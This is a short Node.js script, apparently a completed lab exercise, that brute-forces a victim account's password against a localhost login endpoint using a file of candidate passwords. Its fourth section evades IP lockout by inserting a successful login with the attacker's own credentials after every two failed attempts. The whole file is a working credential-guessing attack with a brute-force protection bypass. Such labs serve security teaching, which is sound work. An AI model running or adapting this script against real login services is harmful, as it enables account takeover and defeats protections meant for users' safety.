const fs = require("fs");

// TODO1:
// Set the missing configuration
const loginUrl = "http://localhost:3000/login";
const myUsername = "rftrad";
const myPassword = "iwcxai";
const victimUsername = "quwuva";
const inputFilePath = "./candidate-passwords.txt";

const candidates = fs.readFileSync(inputFilePath, "utf-8").split("\n");

async function login(username, password) {
  try {
    const response = await fetch(loginUrl, {
      method: "POST",
      headers: {
        "content-type": "application/json",
      },
      // TODO2:
      // Complete the body of the request
      body: JSON.stringify({
        username,
        password,
      }),
    });

    // TODO3:
    // Detect when the victim login is successful.
    // Print the correct credentials and stop the attack.
    if (response.status === 200 && username !== myUsername) {
      console.log(username, password);
      return true;
    } else {
      console.log("Failed to login with the given credentials");
    }
  } catch (error) {
    console.error("Error:", error.message);
  }
}

// Function to attempt login
async function bruteForce() {
  for (let i = 0; i < candidates.length; i++) {
    passwordToTry = candidates[i].trim();
    const success = await login(victimUsername, passwordToTry);
    if (success) {
      return;
    }
    // TODO 4:
    // The application blocks an IP after several failed attempts.
    // Insert a successfull login attempt at the correct interval
    // to bypass the protection.
    if (i % 2 == 1) {
      await login(myUsername, myPassword);
    }
  }
  console.log("Brute force attempt completed. No valid credentials found.");
}

bruteForce();
